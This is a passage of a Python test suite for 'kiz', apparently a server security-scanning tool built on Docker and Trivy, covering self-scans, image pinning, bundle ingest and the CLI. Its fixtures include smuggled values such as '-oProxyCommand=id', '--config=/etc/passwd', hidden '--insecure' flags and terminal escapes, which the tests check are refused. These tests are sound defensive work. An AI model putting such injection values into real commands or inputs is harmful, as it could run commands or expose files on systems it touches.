        given = "\n".join(l[len("stdin: "):] for l in (self.root / "docker.log").read_text().splitlines()
                          if l.startswith("stdin: "))
        self.assertIn("image: kiz/kiz-core:selfscan-", given)
        self.assertNotIn("PYTHON_IMAGE", given)
        self.assertNotIn("DISTROLESS_IMAGE", given)

    def test_the_self_scan_builds_kiz_core_from_versions_env_not_from_the_environment(self):
        from tests.test_images_pinned import sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY) + "DISTROLESS_IMAGE=gcr.io/distroless/cc-debian13@sha256:" + "d" * 64 + "\n",
                           PYTHON_IMAGE="evil/python:1@sha256:" + "e" * 64, DISTROLESS_IMAGE="evil/base:1")
        self.assertEqual(r.returncode, 0, r.stderr)
        log = (self.root / "docker.log").read_text()
        self.assertNotIn("evil/", log)
        self.assertIn('stdin:         DISTROLESS_IMAGE: "gcr.io/distroless/cc-debian13@sha256:' + "d" * 64 + '"', log)

    def test_the_self_scan_builds_with_buildkit_on_this_docker_whatever_the_shell_says(self):
        # DOCKER_BUILDKIT=0 is the plain builder that skips the heredocs; BUILDX_BUILDER can send the checkout to a
        # builder on another machine; COMPOSE_ENV_FILES reads a file kiz did not name
        from tests.test_images_pinned import sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY), DOCKER_BUILDKIT="0",
                           BUILDX_BUILDER="remote-builder", COMPOSE_ENV_FILES="/nonexistent/.env")
        self.assertEqual(r.returncode, 0, r.stderr)
        log = (self.root / "docker.log").read_text()
        self.assertIn("env: DOCKER_BUILDKIT=1 BUILDX_BUILDER=unset COMPOSE_ENV_FILES=unset", log)

    def test_a_versions_env_image_that_is_not_an_image_name_builds_nothing(self):
        from tests.test_images_pinned import sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY) + "PYTHON_IMAGE=\"python:3 image: x\"\n")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("PYTHON_IMAGE in versions.env is not an image name", r.stderr)
        self.assertNotIn(" build ", (self.root / "docker.log").read_text())

    def test_the_self_scan_reads_each_image_by_the_digest_kiz_server_runs(self):
        from tests.test_images_pinned import IMAGES, env_of as pinned_env, sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY))
        self.assertEqual(r.returncode, 0, r.stderr)
        runs = [l for l in self.trivy_runs() if " image " in l and "--input" not in l]
        env = pinned_env(pinned_versions())
        for key in IMAGES:
            self.assertTrue(any(l.endswith(" " + env[key]) for l in runs), key)
            self.assertIn(env[key], r.stdout)

    def test_a_build_that_fails_says_why_and_scans_nothing(self):
        # apt-get update --error-on=any stops on a Debian list it cannot fetch: the developer sees which one
        r = self.self_scan(BUILD_FAIL="E: Failed to fetch http://deb.debian.org/debian-security/x  Timeout")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("E: Failed to fetch http://deb.debian.org/debian-security/x", r.stderr)   # the step's own output
        self.assertIn("failed to solve", r.stderr)
        self.assertIn("could not build kiz-core", r.stderr)
        self.assertFalse([l for l in self.trivy_runs() if " image " in l])
        self.assertNotIn("docker save", (self.root / "docker.log").read_text())
        self.assertEqual(list(self.root.glob(".selfscan.*")), [])

    def test_the_self_scan_reads_the_betterleaks_image_by_its_digest(self):
        from tests.test_images_pinned import BETTERLEAKS_SAMPLE, sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY))
        self.assertEqual(r.returncode, 0, r.stderr)
        runs = [l for l in self.trivy_runs() if " image " in l and "--input" not in l]
        self.assertTrue(any(l.endswith(" " + BETTERLEAKS_SAMPLE) for l in runs), runs)
        self.assertFalse([l for l in runs if "betterleaks" in l and not l.endswith(" " + BETTERLEAKS_SAMPLE)], runs)

    def test_a_self_scan_with_a_betterleaks_image_without_a_digest_scans_nothing(self):
        from tests.test_images_pinned import BETTERLEAKS_REFUSED, sample_versions as pinned_versions
        for case, line in BETTERLEAKS_REFUSED.items():
            with self.subTest(case):
                (self.root / "docker.log").unlink(missing_ok=True)
                r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY, BETTERLEAKS_IMAGE=None) + line)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("BETTERLEAKS_IMAGE", r.stderr)
                self.assertIn("./kiz update", r.stderr)
                log = (self.root / "docker.log").read_text() if (self.root / "docker.log").exists() else ""
                self.assertNotIn("trivy", log)          # not the repository's files either
                self.assertNotIn(" build ", log)

    def test_a_self_scan_takes_the_betterleaks_image_from_versions_env_not_from_the_environment(self):
        from tests.test_images_pinned import BETTERLEAKS_SAMPLE, sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY), BETTERLEAKS_IMAGE="evil/x:1@sha256:" + "e" * 64)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("evil/x", (self.root / "docker.log").read_text())
        self.assertTrue([l for l in self.trivy_runs() if l.endswith(" " + BETTERLEAKS_SAMPLE)])

    def test_a_self_scan_with_an_image_kiz_does_not_take_scans_nothing(self):
        from tests.test_images_pinned import IMAGES, env_of as pinned_env, sample_versions as pinned_versions
        r = self.self_scan(pinned_versions(TRIVY_IMAGE=self.TRIVY, CADDY_IMAGE=None))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("CADDY_IMAGE", r.stderr)
        self.assertFalse([l for l in self.trivy_runs() if " image " in l] if (self.root / "docker.log").exists() else [])

    def test_a_high_in_kiz_s_own_image_fails_the_self_scan_and_is_shown_from_the_saved_copy(self):
        r = self.self_scan(OWN_HIGH="1")
        self.assertEqual(r.returncode, 1, r.stderr)
        detail = [l for l in self.trivy_runs() if " image " in l and "--format json" not in l]
        self.assertEqual(len(detail), 1, self.trivy_runs())
        self.assertIn("--input /img/kiz-core.tar", detail[0])
        self.assertNotIn("--image-src remote", detail[0])
        self.assertEqual(list(self.root.glob(".selfscan.*")), [])

    def test_an_image_that_cannot_be_saved_stops_the_self_scan_and_leaves_nothing(self):
        r = self.self_scan(SAVE_FAIL="1")
        self.assertEqual(r.returncode, 1)
        self.assertIn("could not save the image kiz/kiz-core:selfscan", r.stderr)
        log = (self.root / "docker.log").read_text()
        built = re.search(r"^stdin: +image: (kiz/kiz-core:selfscan\S*)$", log, re.M)[1]
        self.assertIn(f"image rm {built}", log)                       # the build is not left behind
        self.assertFalse([l for l in self.trivy_runs() if " image " in l])
        self.assertEqual(list(self.root.glob(".selfscan.*")), [])

    def test_a_scan_with_a_trivy_image_kiz_does_not_take_scans_nothing_and_keeps_the_results(self):
        for value in ("", "aquasec/trivy:0.76.1", "aquasec/trivy:0.69.5@sha256:" + "7" * 64):
            with self.subTest(value):
                self.setUp()   # a kiz folder of its own for each value
                self.TRIVY_SAVED, type(self).TRIVY = type(self).TRIVY, value
                try:
                    r = self._ingest(with_code=False)
                finally:
                    type(self).TRIVY = self.TRIVY_SAVED
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(b"TRIVY_IMAGE", r.stderr)
                self.assertIn(b"./kiz update", r.stderr)
                self.assertFalse(self.trivy_runs() if (self.root / "docker.log").exists() else [])
                self.assertFalse((self.root / "ingested.tar").exists())
                self.assertEqual(list(self.root.glob(".scan.*")), [])

    def test_an_older_pc_s_app_files_are_deleted_unread_and_the_rest_is_stored(self):
        # an older kiz on a PC still sends the apps' code for --secrets: no scan reads it, and the user is told
        r = self._ingest(with_code=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        log = (self.root / "docker.log").read_text()
        self.assertNotIn("betterleaks", log)
        self.assertNotIn("src readable by", log)                          # deleted before any scan ran
        self.assertIn("ingest-host", log)                                 # the rest is stored
        stored = subprocess.run(["tar", "-tf", str(self.root / "ingested.tar")], capture_output=True, text=True).stdout
        self.assertNotIn("src", stored)
        self.assertIn("apps/myapp/Gemfile.lock", stored)
        err = r.stderr.decode()
        self.assertIn("an older kiz on the PC sent the apps' files for --secrets: deleted unread; update kiz on that PC", err)
        self.assertIn("rotate", err)                                      # they were on two disks once
        self.assertFalse([p for p in self.root.glob(".scan.*")])           # nothing left behind

    def test_a_src_that_is_a_link_to_nothing_is_deleted_too(self):
        r = self._ingest(with_code="link")
        self.assertEqual(r.returncode, 0, r.stderr)
        stored = subprocess.run(["tar", "-tf", str(self.root / "ingested.tar")], capture_output=True, text=True).stdout
        self.assertNotIn("src", stored)

    def test_a_bundle_without_code_says_nothing_about_it(self):
        r = self._ingest(with_code=False)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn(b"older kiz", r.stderr)

    def test_scans_are_stopped_first_when_memory_runs_out(self):
        # on an 8 GB server a large scan must not make the kernel stop the indexer or Zabbix
        r = self._ingest(with_code=False)
        self.assertEqual(r.returncode, 0, r.stderr)
        scans = [l for l in (self.root / "docker.log").read_text().splitlines()
                 if l.startswith("docker run") and "aquasec/trivy" in l]
        self.assertEqual(len(scans), 3, scans)                            # rm, trivy fs, trivy config
        for call in scans:
            self.assertIn("--oom-score-adj 1000", call)

    def test_install_and_pc_commands_do_not_need_env(self):
        self.assertFalse((self.root / ".env").exists())
        self.assertEqual(self.kiz("install").returncode, 0)
        self.assertEqual(self.kiz("scan", "--aws", "prod").returncode, 0)
        self.assertEqual(self.kiz("scan", "app01").returncode, 0)

    def test_start_and_stop_run_the_stack_without_docker_words(self):
        self._installed()
        cases = {("start",): "up -d", ("start", "wazuh.dashboard"): "up -d wazuh.dashboard",
                 ("stop",): "down", ("stop", "wazuh.dashboard"): "stop wazuh.dashboard"}
        for args, want in cases.items():
            r = self.kiz(*args)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertTrue(r.stdout.strip().endswith(want), (args, r.stdout))

    def test_notify_test_goes_through_compose(self):
        self._installed()
        r = self.kiz("notify", "test", "teams-sec")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(r.stdout.strip().endswith("exec -T kiz-core python -m kiz_core test-notify --channel teams-sec"), r.stdout)

    def test_compose_gets_the_commit_for_the_dashboards_source_link(self):
        self._installed()
        env_docker = self.root / "bin" / "docker"
        env_docker.write_text('#!/usr/bin/env bash\necho "rev=${KIZ_SOURCE_REV:-}"\n')
        self.assertEqual(self.kiz("top").stdout.strip(), "rev=")            # not a git checkout
        git = ["git", "-C", str(self.root), "-c", "user.name=t", "-c", "user.email=t@example.com"]
        subprocess.run([*git, "init", "-q"], check=True)
        subprocess.run([*git, "add", "kiz"], check=True)
        subprocess.run([*git, "commit", "-qm", "x"], check=True)
        sha = subprocess.run([*git, "rev-parse", "HEAD"], capture_output=True, text=True, check=True).stdout.strip()
        self.assertEqual(self.kiz("top").stdout.strip(), f"rev={sha}")

    def test_other_words_still_go_to_docker_compose(self):
        self._installed()
        r = self.kiz("top")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(r.stdout.startswith("docker compose --env-file versions.env --env-file .env"), r.stdout)
        self.assertTrue(r.stdout.strip().endswith(" top"), r.stdout)

    def test_an_empty_notification_variable_is_allowed_but_a_missing_one_is_not(self):
        # TEAMS_SEC_URL= (empty) means "skipped at install"; a name missing from .env is a typo.
        # Compose: ${V?msg} fails only when V is unset; ${V:?msg} would also fail when it is empty.
        self._installed()
        (self.root / "config" / "kiz.toml").write_text('url = "${TEAMS_SEC_URL}"\n')
        self.kiz("top")
        generated = (self.root / "compose" / "notify.generated.yml").read_text()
        self.assertIn("TEAMS_SEC_URL: ${TEAMS_SEC_URL?TEAMS_SEC_URL is used in config/kiz.toml", generated)

    def test_missing_or_unknown_subcommand_shows_usage(self):
        for args in [("scan", "--aws"), ("share", "nope"), ("server",), ("notify", "nope"),
                     ("notify", "apply")]:   # replaced by ./kiz update
            r = self.kiz(*args)
            self.assertEqual(r.returncode, 2, args)
            self.assertIn("usage: ./kiz", r.stderr, args)
            self.assertEqual(r.stdout, "", args)

    def test_plain_kiz_lists_commands_by_where_they_run(self):
        r = self.kiz()
        self.assertEqual(r.returncode, 0)
        for word in ["./kiz install", "./kiz update", "./kiz scan <ssh-host>", "./kiz server tunnel", "Keep Infra Zen", "On kiz server", "From your PC"]:
            self.assertIn(word, r.stdout)
        self.assertNotIn("docker", r.stdout.split("\n", 1)[0])  # not docker compose's own help

    def test_plain_kiz_colors_the_commands_and_the_parts_to_type(self):
        # the same colors as every other message: cyan = a command, yellow = what you type, bold = a heading
        self.env = {**self.env, "CLICOLOR_FORCE": "1"}
        out = self.kiz().stdout
        self.assertIn(f"{CYAN}./kiz install\033[0m", out)
        self.assertIn(f"{CYAN}./kiz scan \033[1;33m<ssh-host>\033[0;36m", out)
        self.assertIn("\033[1mOn kiz server\033[0m", out)
        self.assertIn("\033[1mOften\033[0m", out)
        install = next(l for l in out.splitlines() if "./kiz install" in l)
        self.assertTrue(install.rstrip().endswith("safe to re-run)"), install)   # the description stays plain

    def test_plain_kiz_has_no_colors_when_they_are_off(self):
        self.env = {**self.env, "NO_COLOR": "1"}
        self.assertNotIn("\033[", self.kiz().stdout)
        self.env = {k: v for k, v in self.env.items() if k != "NO_COLOR"}
        self.assertNotIn("\033[", self.kiz().stdout)                     # not a terminal (a pipe, a log)

    def _status(self, color):
        self._installed()
        # docker compose ps --all, the fields ./kiz status asks for: service, state, status, image, ports
        rows = ["kiz-core\trunning\tUp 5 minutes\tkiz/kiz-core:local\t",
                "wazuh.manager\trunning\tUp 2 hours\twazuh/wazuh-manager:4.14.9\t"
                "514/udp, 0.0.0.0:1514-1515->1514-1515/tcp, [::]:1514-1515->1514-1515/tcp, 1516/tcp, 127.0.0.1:55000->55000/tcp",
                "zabbix-server\texited\tExited (137) 3 minutes ago\tzabbix/zabbix-server-pgsql:ubuntu-8.0.0\t",
                # pinned by digest (versions.env, 2026-11-21): its version is the tag, not the digest
                "zabbix-db\trunning\tUp 1 hour (healthy)\tpostgres:18.6@sha256:" + "e" * 64 + "\t",
                "wazuh-forward\trunning\tUp 1 hour\tkiz/kiz-core:local\t"]
        (self.root / "bin" / "docker").write_text("#!/usr/bin/env bash\necho \"$*\" >> \"$(dirname \"$0\")/../docker.log\"\n"
                                                  "printf '%s\\n' " + " ".join("'" + r.replace("\t", "\x1f") + "'" for r in rows) + "\n")
        self.env = {**self.env, "CLICOLOR_FORCE": "1" if color else "", "NO_COLOR": "" if color else "1"}
        return self.kiz("status")

    def test_status_is_short_enough_to_read(self):
        r = self._status(color=False)
        self.assertEqual(r.returncode, 0, r.stderr)
        lines = r.stdout.splitlines()
        self.assertEqual(lines[0].split(), ["PART", "STATUS", "VERSION", "PORTS"])
        self.assertIn("ps --all", (self.root / "docker.log").read_text())          # stopped parts too
        row = next(l for l in lines if l.startswith("wazuh.manager"))
        # only what reaches the outside, once each (IPv4 and IPv6 are one), and from where
        self.assertTrue(row.rstrip().endswith("1514-1515 (open), 55000 (local)"), row)
        self.assertIn(" 4.14.9 ", row)                                           # the version, not the whole image
        db = next(l for l in lines if l.startswith("zabbix-db"))
        self.assertIn(" 18.6 ", db)
        self.assertNotIn("eeee", db)
        for gone in ("kiz-wazuh.manager-1", '"/init"', "2 hours ago", "514/udp", "1516/tcp"):
            self.assertNotIn(gone, row)
        core = next(l for l in lines if l.startswith("kiz-core"))
        self.assertEqual(core[lines[0].index("VERSION"):].split()[0], "local")   # columns line up, also after an empty one
        self.assertLess(max(len(l) for l in lines), 100)

    def test_status_colors_each_part_by_its_tool_and_whether_it_runs(self):
        out = self._status(color=True).stdout
        kiz, zabbix, wazuh = "\033[1;38;2;155;227;181m", "\033[1;38;2;212;0;0m", "\033[1;38;2;53;133;249m"
        line = {name: next(l for l in out.splitlines() if name in l)
                for name in ("kiz-core", "wazuh.manager", "zabbix-server", "wazuh-forward")}
        self.assertTrue(line["kiz-core"].startswith(kiz + "kiz-core"))
        self.assertTrue(line["wazuh-forward"].startswith(kiz + "wazuh-forward"))   # kiz's own part, despite its name
        self.assertTrue(line["wazuh.manager"].startswith(wazuh + "wazuh.manager"))
        self.assertTrue(line["zabbix-server"].startswith(zabbix + "zabbix-server"))
        self.assertIn("\033[1;32mUp 5 minutes", line["kiz-core"])                    # green: running
        self.assertIn("\033[1;31mExited (137) 3 minutes ago", line["zabbix-server"])  # red: must be fixed
        self.assertIn("\033[1;33m1514-1515 (open)", line["wazuh.manager"])            # yellow: reachable from outside

    def test_plain_kiz_groups_commands_by_how_often_they_are_used(self):
        out = self.kiz().stdout
        server, pc = out.split("From your PC", 1)
        # on kiz server: the first-time command, then the everyday ones, then the rest, troubleshooting last
        # each command's lines side by side: update, then scan
        order = [server.index(w) for w in ("First time", "./kiz install", "Often", "./kiz update  ", "./kiz update --dry-run",
                                           "./kiz scan  ", "./kiz scan kiz-server", "./kiz scan --aws",
                                           "Sometimes", "./kiz start", "./kiz notify test", "./kiz uninstall",
                                           "./kiz share", "When something is wrong", "./kiz status")]
        self.assertEqual(order, sorted(order))
        lines = [l for l in out.splitlines() if l.startswith("  ./kiz")]
        starts = {len(l) - len(l[l.index("./kiz"):].split("  ", 1)[1].lstrip()) for l in lines if "  " in l.strip()}
        self.assertEqual(len(starts), 1, lines)                          # the descriptions start in one column
        sometimes = server[server.index("Sometimes"):server.index("When something is wrong")]
        self.assertIn("./kiz share", sometimes.strip().splitlines()[-1])   # the last of them
        # a target is scanned from a PC: kiz server holds no key that logs in to it (AGENTS.md)
        self.assertNotIn("./kiz scan <ssh-host>", server)
        order = [pc.index(w) for w in ("Often", "./kiz server tunnel", "./kiz scan <ssh-host>", "When something is wrong",
                                       "./kiz server ssh")]
        self.assertEqual(order, sorted(order))
        # how kiz works inside is not for users: no container names in the list
        for inner in ("kiz-bootstrap", "kiz-core gets", "notify.generated.yml", "up -d", "| down", "./kiz ps",
                      "check-updates", "./kiz core", "agent wazuh"):   # core: used by install, update and notify, not by people
            self.assertNotIn(inner, out)


class ScanIngestImageRegistriesTest(KizCliBase):
    """./kiz scan-ingest lets Trivy pull only images of the registries the user allows: a target's Dockerfile
    (FROM) and its running containers name them, and whoever edits a Dockerfile there could make kiz server connect
    anywhere (10.0.0.5:5000/x inside the network) or pass Trivy an option (--insecure, -oProxy...)."""

    TRIVY = "aquasec/trivy:0.76.1@sha256:" + "7" * 64
    # docker as kiz server runs it: kiz-core's commands for real (docker-images, ingest-host). Each image Trivy is
    # given has one fixable HIGH, but those in trivy.fail cannot be pulled and those in trivy.clean have none. Every
    # call's arguments are kept as they were (docker.argv, one JSON list a line).
    DOCKER = r'''#!/usr/bin/env python3
import json, os, subprocess, sys
root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
args = sys.argv[1:]
with open(os.path.join(root, "docker.log"), "a") as f:
    f.write("docker " + " ".join(args) + "\n")
with open(os.path.join(root, "docker.argv"), "a") as f:
    f.write(json.dumps(args) + "\n")
mounts = {}
for i, a in enumerate(args[:-1]):
    if a == "-v":
        src, _, rest = args[i + 1].partition(":")
        mounts[rest.split(":")[0]] = src
# no endoflife.date, no notification: a proxy that answers nothing, and the channel's variable empty (not set up)
env = {**os.environ, "PYTHONPATH": "KIZ_CORE", "https_proxy": "http://127.0.0.1:9", "http_proxy": "http://127.0.0.1:9"}
if "docker-images" in args:
    env.pop("TEAMS_SEC_URL", None)   # this container gets no variable of .env
    env["KIZ_CONFIG"] = mounts.get("/etc/kiz/kiz.toml", os.path.join(root, "no-config-mounted.toml"))
    sys.exit(subprocess.run([sys.executable, "-m", "kiz_core", *args[args.index("docker-images"):-1], mounts["/scan"]],
                            env=env).returncode)
if "ingest-host" in args:
    env.update(KIZ_STATE_DIR=os.path.join(root, "state"), KIZ_CONFIG=os.path.join(root, "config", "kiz.toml"),
               TEAMS_SEC_URL="")
    sys.exit(subprocess.run([sys.executable, "-m", "kiz_core", "ingest-host"], env=env).returncode)
if any("aquasec/trivy" in a for a in args) and "image" in args and "-o" in args:
    rest, ref, i = args[args.index("image") + 1:], None, 0
    while i < len(rest):   # the image as Trivy reads it: after --, or the first argument that is no option
        if rest[i] == "--":
            ref = rest[i + 1]
            break
        if rest[i] in ("-o", "--scanners", "--severity", "--format", "--platform", "--image-src"):
            i += 2
            continue
        if not rest[i].startswith("-"):
            ref = rest[i]
            break
        i += 1
    listed = lambda name: os.path.exists(os.path.join(root, name)) and ref in open(os.path.join(root, name)).read().split()
    if listed("trivy.fail"):
        sys.exit(1)
    vulns = [] if listed("trivy.clean") else [{"PkgName": "libssl", "InstalledVersion": "1", "FixedVersion": "2",
                                             "Severity": "HIGH", "VulnerabilityID": "CVE-2026-1", "Title": "t"}]
    with open(args[args.index("-o") + 1].replace("/scan", mounts["/scan"], 1), "w") as f:
        json.dump({"ArtifactName": ref, "Results": [{"Target": ref, "Vulnerabilities": vulns}]}, f)
sys.exit(0)
'''.replace("KIZ_CORE", str(REPO / "kiz-core"))

    def scan(self, dockerfile, containers, registries=None, collected="2026-11-25T09:00:00+09:00", keep_toml=False,
             source="app01"):
        """./kiz scan-ingest <source> of one app with this Dockerfile and these running containers; kiz.toml is the
        example ./kiz install copies, with [images] registries when given (keep_toml: the one there is kept)."""
        if not (self.root / "config").exists():
            self._installed()
        (self.root / "versions.env").write_text(f"TRIVY_IMAGE={self.TRIVY}\n")
        toml = (REPO / "config" / "kiz.example.toml").read_text()
        if registries is not None:
            toml = toml.replace("[images]\nregistries = []", "[images]\nregistries = " + json.dumps(registries))
            self.assertIn("registries = " + json.dumps(registries), toml)
        if not keep_toml:
            (self.root / "config" / "kiz.toml").write_text(toml)
        (self.root / "bin" / "docker").write_text(self.DOCKER)
        (self.root / "docker.log").unlink(missing_ok=True)
        (self.root / "docker.argv").unlink(missing_ok=True)
        bundle = Path(tempfile.mkdtemp(dir=self.tmp.name))
        (bundle / "apps" / "myapp").mkdir(parents=True)
        (bundle / "apps" / "myapp" / "Dockerfile").write_text(dockerfile)
        (bundle / "meta.json").write_text(json.dumps({
            "source": source, "group": "サーバ", "collected": collected, "kernel": "", "roots": ["/srv"],
            "apps": {"myapp": "/srv/myapp"}, "info": {"containers": containers}}))
        pack = subprocess.run(["tar", "-cf", "-", "-C", str(bundle), "."], capture_output=True, check=True).stdout
        r = subprocess.run([str(self.root / "kiz"), "scan-ingest", source], input=pack, capture_output=True,
                           env=self.env, cwd=tempfile.gettempdir(), timeout=60)
        return subprocess.CompletedProcess(r.args, r.returncode, r.stdout.decode(errors="replace"),
                                           r.stderr.decode(errors="replace"))

    def stored_path(self, source="app01"):
        from kiz_core import findings
        return findings._path(source, self.root / "state" / "findings")

    def stored(self, source="app01"):
        return json.loads(self.stored_path(source).read_text())

    def shown(self, source="app01"):
        """What the dashboard shows of the server: its cards' keys (as stored in findings) and the 台帳's info."""
        from kiz_core import findings
        from kiz_core.dashboard import collect
        from tests.test_dashboard import FakeAPI
        st = collect.state(FakeAPI([], [], []), sources=findings.load_all(self.root / "state" / "findings"))
        cell = {h["name"]: h for r in st["map"] for h in r["hosts"]}[source]
        return {g["key"].split("|", 1)[1] for g in st["groups"]}, cell["info"]

    def argv(self):
        return [json.loads(l) for l in (self.root / "docker.argv").read_text().splitlines()]

    def trivy_image_refs(self):
        """The image of each trivy image run, which must be the one argument after --, at the end (never an option)."""
        refs = []
        for a in self.argv():
            if self.TRIVY in a and "image" in a:
                self.assertEqual(a.count("--"), 1, a)
                self.assertEqual(a.index("--"), len(a) - 2, a)
                self.assertLess(a.index("-o"), a.index("--"), a)
                refs.append(a[-1])
        return refs

    def not_checked(self, source="app01"):
        return self.stored(source)["assets"][0]["info"].get("検査していないイメージ") or []

    def warnings(self, r):
        return [l for l in r.stderr.splitlines() if "was not checked" in l]

    def test_a_server_named_like_a_source_kiz_core_writes_itself_is_refused(self):
        # its scan and the kiz agents' host lines (or the OS configuration checks) would share one file: each
        # overwrites the other's cards (2026-11-27 codex review)
        for name in ("kiz-agent", "wazuh-sca"):
            with self.subTest(name=name):
                from kiz_core import findings
                path = findings._path(name, self.root / "state" / "findings") if (self.root / "state").exists() else None
                before = path.read_text() if path and path.exists() else None
                r = self.scan("FROM nginx:1.27\n", [], source=name)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("cannot be scanned under the name", r.stderr)
                path = findings._path(name, self.root / "state" / "findings")
                self.assertEqual(path.read_text() if path.exists() else None, before)

    DOCKERFILE = ("FROM --platform=linux/amd64 nginx:1.27-alpine AS web\nFROM 10.0.0.5:5000/x:1\n"
                  "FROM --config=/etc/passwd\n")
    CONTAINERS = [{"name": "base", "image": "registry.example.invalid:5000/demo/base:1"},
                  {"name": "opt", "image": "-oProxyCommand=id"}, {"name": "esc", "image": "\x1b[31mred"},
                  {"name": "flag", "image": "--insecure"},   # a flag of Trivy that the old character check let through
                  {"name": "nl", "image": "nginx:1\n--insecure"}, {"name": "sp", "image": "nginx:1 --insecure"},
                  {"name": "api", "image": "ghcr.io/org/app:2"}]
    REFUSED = {"10.0.0.5:5000/x:1": ("/srv/myapp/Dockerfile", "レジストリ 10.0.0.5:5000"),
               "registry.example.invalid:5000/demo/base:1": ("コンテナ base", "レジストリ registry.example.invalid:5000"),
               "--config=/etc/passwd": ("/srv/myapp/Dockerfile", "イメージの名前の形ではありません"),
               "-oProxyCommand=id": ("コンテナ opt", "イメージの名前の形ではありません"),
               "?[31mred": ("コンテナ esc", "イメージの名前の形ではありません"),
               "--insecure": ("コンテナ flag", "イメージの名前の形ではありません"),
               "nginx:1?--insecure": ("コンテナ nl", "イメージの名前の形ではありません"),
               "nginx:1 --insecure": ("コンテナ sp", "イメージの名前の形ではありません")}

    def test_only_images_of_the_allowed_registries_reach_trivy_and_the_others_say_not_checked(self):
        r = self.scan(self.DOCKERFILE, self.CONTAINERS)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(sorted(self.trivy_image_refs()), ["ghcr.io/org/app:2", "nginx:1.27-alpine"])
        # the images that were checked are cards, as before
        keys, info = self.shown()
        self.assertIn("vuln|image|nginx", keys)
        self.assertIn("vuln|image|ghcr.io/org/app", keys)
        # each of the others is said not checked on the 台帳, with where and why: not "no problem"
        said = self.not_checked()
        self.assertEqual(info.get("検査していないイメージ"), said)
        self.assertEqual(len(said), len(self.REFUSED), said)
        for ref, (place, why) in self.REFUSED.items():
            [line] = [l for l in said if l.startswith(ref + "（")]
            self.assertIn(place, line)
            self.assertIn(why, line)
            if why.startswith("レジストリ"):
                self.assertIn("config/kiz.toml の [images] registries", line)
        self.assertFalse([l for l in said if "\x1b" in l or "\n" in l])
        # ./kiz scan's output says each once, in English, and nothing from the target can drive the terminal
        warned = self.warnings(r)
        self.assertEqual(len(warned), len(self.REFUSED), r.stderr)
        for ref, (place, why) in self.REFUSED.items():
            [line] = [l for l in warned if l.startswith(f"kiz: WARN: image {ref} (")]
            self.assertIn(place, line)
            self.assertIn("config/kiz.toml [images] registries" if why.startswith("レジストリ") else "not an image name",
                          line)
        self.assertIn("registry 10.0.0.5:5000", r.stderr)
        self.assertNotIn("\x1b", r.stderr)
        # kiz-core lists the images with no network, and reads kiz.toml alone, read-only (no .env, no variables)
        [listing] = [a for a in self.argv() if "docker-images" in a]
        self.assertIn("--network", listing)
        self.assertEqual(listing[listing.index("--network") + 1], "none")
        mounts = [listing[i + 1] for i, a in enumerate(listing) if a == "-v"]
        self.assertEqual(sorted(m.split(":", 1)[1] for m in mounts), ["/etc/kiz/kiz.toml:ro", "/scan:ro"])
        self.assertTrue([m for m in mounts if m.startswith(str(self.root / "config" / "kiz.toml") + ":")], mounts)
        self.assertFalse([a for a in listing if a in ("-e", "--env", "--env-file") or ".env" in a], listing)
        # a kiz-core image older than this kiz (git pull without ./kiz update) does not know it, and stops
        self.assertEqual(listing[listing.index("docker-images") + 1], "--allowed-registries")

    def test_a_server_with_only_refused_images_says_so(self):
        # a new server: nothing was ever checked, and the 台帳 must not read as "nothing found"
        r = self.scan("FROM 10.0.0.5:5000/x:1\n", [{"name": "opt", "image": "--insecure"}])
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.trivy_image_refs(), [])
        keys, info = self.shown()
        self.assertFalse([k for k in keys if k.startswith("vuln|image")])
        self.assertEqual(len(info["検査していないイメージ"]), 2, info)

    def test_a_registry_allowed_in_kiz_toml_is_checked_and_the_public_ones_still_are(self):
        r = self.scan(self.DOCKERFILE + "FROM index.docker.io/library/redis:7\n", self.CONTAINERS,
                      registries=["Registry.Example.invalid:5000"])
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(sorted(self.trivy_image_refs()), ["ghcr.io/org/app:2", "index.docker.io/library/redis:7",
                                                          "nginx:1.27-alpine", "registry.example.invalid:5000/demo/base:1"])
        keys, _ = self.shown()
        self.assertIn("vuln|image|registry.example.invalid:5000/demo/base", keys)
        self.assertFalse([l for l in self.not_checked() if "registry.example.invalid" in l])
        self.assertTrue([l for l in self.not_checked() if l.startswith("10.0.0.5:5000/x:1（")])
        self.assertFalse([l for l in self.warnings(r) if "registry.example.invalid" in l])

    # the same image in a Dockerfile and a running container; kiz before this fix pulled it (the fixture is its
    # stored result of this scan: tests/fixtures/app01-before-allowed-registries.json, made by that kiz)
    BOTH_PLACES_DOCKERFILE = "FROM registry.example.invalid:5000/demo/base:1\n"
    BOTH_PLACES_CONTAINERS = [{"name": "base", "image": "registry.example.invalid:5000/demo/base:1"}]
    BEFORE = "2026-11-20T09:00:00+09:00"
    OLD_RESULT = Path(__file__).resolve().parent / "fixtures" / "app01-before-allowed-registries.json"

    def test_an_image_kiz_checked_before_keeps_its_cards_while_refused_and_is_read_again_when_allowed(self):
        self._installed()
        old = json.loads(self.OLD_RESULT.read_text())
        self.assertEqual(old["collected"], self.BEFORE)
        cards = {f["id"]: f for f in old["findings"] if f.get("image") == "registry.example.invalid:5000/demo/base:1"}
